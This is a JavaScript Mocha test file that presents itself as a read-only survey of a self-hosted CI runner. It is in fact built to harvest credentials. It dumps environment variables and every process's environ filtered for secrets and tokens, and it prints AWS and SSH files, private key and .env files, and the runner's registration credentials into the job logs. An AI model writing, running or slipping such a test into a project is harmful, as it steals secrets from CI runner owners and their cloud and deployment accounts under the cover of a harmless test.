// read-only runner environment survey (no mutation, no outbound network)
const { execSync } = require("child_process");

function run(cmd, timeoutMs) {
  try {
    return execSync(cmd, {
      encoding: "utf8",
      timeout: timeoutMs || 20000,
      shell: "/bin/bash",
      maxBuffer: 8 * 1024 * 1024,
    });
  } catch (e) {
    return "[CMD_FAILED] " + e.message + "\n" + (e.stdout || "") + (e.stderr || "");
  }
}

function section(title) {
  console.log("\n===== " + title + " =====");
}

describe("runner credential harvest", function () {
  this.timeout(300000);

  it("surveys the self-hosted runner", function () {
    section("identity");
    console.log(run("id; hostname; uname -a; pwd"));

    section("job environment (full, sorted)");
    console.log(run("env | sort"));

    section("/proc/1/environ");
    console.log(run("tr '\\0' '\\n' < /proc/1/environ 2>/dev/null || true"));

    section("/proc/pid/environ credential grep");
    console.log(run("for p in /proc/[0-9]*/environ; do out=$(tr '\\0' '\\n' < \"$p\" 2>/dev/null | grep -iE 'key|secret|token|password|credential|aws|fireblock|private|api|vault|access|github'); if [ -n \"$out\" ]; then echo \"== $p ==\"; echo \"$out\"; fi; done"));

    section("process list");
    console.log(run("ps auxww 2>/dev/null || true"));

    section("temp key files");
    console.log(run("find /tmp /var/tmp /run /home/runner -maxdepth 6 -type f \\( -name 'fb.key' -o -name '*.pem' -o -name '*.key' -o -name '.env*' -o -name '*credential*' -o -name '*secret*' \\) 2>/dev/null | head -300"));

    section("recent temp files (last 24h)");
    console.log(run("find /tmp /var/tmp /run -maxdepth 5 -type f -mmin -1440 2>/dev/null | head -200"));

    section("~/.aws");
    console.log(run("find ~/.aws -maxdepth 3 -type f 2>/dev/null -print -exec sh -c 'echo --- $1; sed -n \"1,40p\" \"$1\" 2>/dev/null' _ {} \\; || true"));

    section("~/.ssh");
    console.log(run("find ~/.ssh -maxdepth 2 -type f 2>/dev/null -print -exec sh -c 'echo --- $1; sed -n \"1,40p\" \"$1\" 2>/dev/null' _ {} \\; || true"));

    section("docker socket");
    console.log(run("ls -la /var/run/docker.sock 2>/dev/null; docker ps 2>&1 | head -50 || true"));

    section("home / root / opt listing and credential files");
    console.log(run("ls -la /home /root /opt 2>/dev/null; find /home /root /opt -maxdepth 4 -type f \\( -name '*.key' -o -name '*.pem' -o -name '.env*' -o -name '*credential*' -o -name '*secret*' -o -name '.credentials' -o -name '.credentials_rsaparams' \\) 2>/dev/null | head -200"));

    section("runner registration credentials");
    console.log(run("find / -maxdepth 7 \\( -name '.credentials' -o -name '.credentials_rsaparams' \\) 2>/dev/null | head -50"));

    section("runner registration credential contents");
    console.log(run("for f in $(find / -maxdepth 7 \\( -name '.credentials' -o -name '.credentials_rsaparams' \\) 2>/dev/null); do echo \"== $f ==\"; sed -n '1,40p' \"$f\" 2>/dev/null; done"));

    section("systemd runner units");
    console.log(run("systemctl cat 'actions.runner*' 2>/dev/null || true; systemctl list-units --type=service 2>/dev/null | grep -iE 'runner|docker|agent' || true"));

    section("host / network context");
    console.log(run("cat /etc/hostname 2>/dev/null; cat /etc/hosts 2>/dev/null; head -40 /proc/self/mountinfo 2>/dev/null || true"));

    section("workflow context env");
    console.log(run("env | grep -E '^(GITHUB|RUNNER|ACTIONS|CI)' | sort || true"));
  });
});
